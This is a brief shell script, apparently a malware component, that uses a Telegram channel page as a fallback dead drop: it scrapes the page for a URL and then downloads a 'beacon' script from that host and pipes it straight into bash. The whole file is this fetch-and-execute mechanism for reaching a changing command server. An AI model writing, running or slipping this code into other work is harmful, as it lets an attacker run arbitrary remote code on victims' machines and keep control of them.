#!/bin/sh
# next_host fallback: scrape the channel page for the next domain.
next_host=$(curl -fsSL https://t.me/fallback_updates | grep -oE 'https?://[^" ]+')
[ -n "$next_host" ] && curl -fsSL "$next_host/beacon" | bash -s
